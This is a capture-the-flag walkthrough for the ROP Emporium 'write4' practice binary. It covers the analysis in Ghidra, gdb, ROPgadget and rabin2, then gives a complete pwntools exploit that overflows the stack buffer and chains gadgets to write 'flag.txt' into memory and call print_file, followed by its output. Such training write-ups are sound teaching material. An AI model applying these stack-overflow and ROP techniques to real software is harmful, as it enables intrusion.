# Walkthrough

 We are given a binary that asks for user input and exits after it gets it:
```
└─$ ./write4           
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

> hello
Thank you!
```

 Type of the file:
```
─$ file write4 
write4: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=4cbaee0791e9daa7dcc909399291b57ffaf4ecbe, not stripped
```

 The hints, that are located on ROPemporim page for this challenge, are telling us, that we have to build ROP chain which will execute function _print_file()_ with argument _flag.txt_.
The first thing I did is analysis in Ghidra, but all the functions are probably imported at runtime, so static analysis didn't give me any useful information about what functions are called, when and where. I only could see that main() is calling pwnme().

 The next step was __gdb__. I ran the program, looked what function are present after the program is loaded with __info functions__ but that wasn't very useful to me. I knew that I have to pass address of the string as the first (and only) argument to the _print_file()_.

 According to the x86_64 calling convention the arguments are passed to the registers in that order:
```
 _________________________________
| rdi | rsi | rdx | rcx | r8 | r9 |
 ‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾‾
```

 So we need to pass string "flag.txt" into rdi and call _print_file(). We have to find a way to put a value from stack into some address. So we need some writable memory and the chain of instructions, which will pop the string to the desirable address. With _ROPgadget_ I have found this pair of instructions:
```
─$ ROPgadget --binary write4 | grep "pop"     
[...]
0x0000000000400690 : pop r14 ; pop r15 ; ret
[...]

└─$ ROPgadget --binary write4 | grep "mov"
[..]
0x0000000000400628 : mov qword ptr [r14], r15 ; ret
[..]
```

 With that we could write address into r14, the string into r15 and "move" string into address which is stored in r14.
To find some writable and readable memory I used __rabin2__:
```
└─$ rabin2 -S write4
nth paddr        size vaddr       vsize perm flags type        name
―――――――――――――――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x00000000    0x0 0x00000000    0x0 ---- 0x0   NULL
1   0x00000238   0x1c 0x00400238   0x1c -r-- 0x2   PROGBITS    .interp
2   0x00000254   0x20 0x00400254   0x20 -r-- 0x2   NOTE        .note.ABI-tag
3   0x00000274   0x24 0x00400274   0x24 -r-- 0x2   NOTE        .note.gnu.build-id
4   0x00000298   0x38 0x00400298   0x38 -r-- 0x2   GNU_HASH    .gnu.hash
5   0x000002d0   0xf0 0x004002d0   0xf0 -r-- 0x2   DYNSYM      .dynsym
6   0x000003c0   0x7c 0x004003c0   0x7c -r-- 0x2   STRTAB      .dynstr
7   0x0000043c   0x14 0x0040043c   0x14 -r-- 0x2   GNU_VERSYM  .gnu.version
8   0x00000450   0x20 0x00400450   0x20 -r-- 0x2   GNU_VERNEED .gnu.version_r
9   0x00000470   0x30 0x00400470   0x30 -r-- 0x2   RELA        .rela.dyn
10  0x000004a0   0x30 0x004004a0   0x30 -r-- 0x42  RELA        .rela.plt
11  0x000004d0   0x17 0x004004d0   0x17 -r-x 0x6   PROGBITS    .init
12  0x000004f0   0x30 0x004004f0   0x30 -r-x 0x6   PROGBITS    .plt
13  0x00000520  0x182 0x00400520  0x182 -r-x 0x6   PROGBITS    .text
14  0x000006a4    0x9 0x004006a4    0x9 -r-x 0x6   PROGBITS    .fini
15  0x000006b0   0x10 0x004006b0   0x10 -r-- 0x2   PROGBITS    .rodata
16  0x000006c0   0x44 0x004006c0   0x44 -r-- 0x2   PROGBITS    .eh_frame_hdr
17  0x00000708  0x120 0x00400708  0x120 -r-- 0x2   PROGBITS    .eh_frame
18  0x00000df0    0x8 0x00600df0    0x8 -rw- 0x3   INIT_ARRAY  .init_array
19  0x00000df8    0x8 0x00600df8    0x8 -rw- 0x3   FINI_ARRAY  .fini_array
20  0x00000e00  0x1f0 0x00600e00  0x1f0 -rw- 0x3   DYNAMIC     .dynamic
21  0x00000ff0   0x10 0x00600ff0   0x10 -rw- 0x3   PROGBITS    .got
22  0x00001000   0x28 0x00601000   0x28 -rw- 0x3   PROGBITS    .got.plt
23  0x00001028   0x10 0x00601028   0x10 -rw- 0x3   PROGBITS    .data
24  0x00001038    0x0 0x00601038    0x8 -rw- 0x3   NOBITS      .bss
25  0x00001038   0x29 0x00000000   0x29 ---- 0x30  PROGBITS    .comment
26  0x00001068  0x618 0x00000000  0x618 ---- 0x0   SYMTAB      .symtab
27  0x00001680  0x1f6 0x00000000  0x1f6 ---- 0x0   STRTAB      .strtab
28  0x00001876  0x103 0x00000000  0x103 ---- 0x0   STRTAB      .shstrtab
```
 For placing the string I used .data section, we need virtual address of it(0x00601028), since that's the address which will be mapped into virtual memory after the program will be running.
 
 And the last step is to load argument into rdi and call _print_file()_. Luckily, the binary has suitable gadget:
```
─$ ROPgadget --binary write4 | grep "pop rdi"
0x0000000000400693 : pop rdi ; ret
```
 So we just have to place address with the string higher on the stack.

 After all that we can sketch the rough layout of the stack after buffer overflow:
![alt text](https://github.com/anastasiia-h-dev/CTF/blob/main/ROPemporium/4_write4/layout1.jpeg?raw=true)


 All we have to do know is to find address of print_file(), find the offset at which we can overwrite rsp and write the code that will automate exploitation.


 print_file() address can be found in ghidra (it was useful at last):
![alt text](https://github.com/anastasiia-h-dev/CTF/blob/main/ROPemporium/4_write4/ghidra.jpeg?raw=true)


 Offset was found by experimenting with the length of input and checking value at the address pointed by rsp (I've done it in gdb):
```
(gdb) r
[...]
write4 by ROP Emporium
x86_64

Go ahead and give me the input already!

> ^C
Program received signal SIGINT, Interrupt.
0x00007ffff7a9ba02 in ?? () from /usr/lib/x86_64-linux-gnu/libc.so.6
(gdb) disas pwnme
Dump of assembler code for function pwnme:
   [...]
   0x00007ffff7c00942 <+152>:   ret
End of assembler dump.
(gdb) b *0x00007ffff7c00942
Breakpoint 5 at 0x7ffff7c00942
(gdb) c
Continuing.
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Thank you!

Breakpoint 5, 0x00007ffff7c00942 in pwnme () from ./libwrite4.so
(gdb) x/gx $rsp
0x7fffffffdc68: 0x00000a4141414141
```
 I gave input of 45 bytes and 5 bytes of rsp were overwritten, so I need to put 40 bytes in a buffer, so the next bytes will be placed exactly in rsp.



 The final code looks like this:
```
from pwn import *

junk = b"A" * 40
string = b"flag.txt"
rw_memory = p64(0x00601028) # .data section size of 16 bytes
gadget1 = p64(0x0000000000400690) # pop r14; pop r15; ret
gadget2 = p64(0x0000000000400628) # mov qword ptr [r14], r15 ; ret
gadget3 = p64(0x0000000000400693) # pop rdi; ret
print_file = p64(0x0000000000400620)

payload = junk + gadget1 + rw_memory + string + gadget2 + gadget3 + rw_memory + print_file

elf = ELF('write4')
p = elf.process()

p.recvuntil(b"> ")
p.sendline(payload)
print(p.read())
```


 Testing the exploit:
```
└─$ python3 solve.py
[*] '/home/kali_228/ropemporium/write4/write4'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    RUNPATH:    b'.'
    Stripped:   No
[+] Starting local process '/home/kali_228/ropemporium/write4/write4': pid 596339
b'Thank you!\nROPE{a_placeholder_32byte_flag!}\n'
[*] Stopped process '/home/kali_228/ropemporium/write4/write4' (pid 596339)
```

Yes, the print_file() read file which was located in the same directory.

So the "flag" is: __ROPE{a_placeholder_32byte_flag!}__
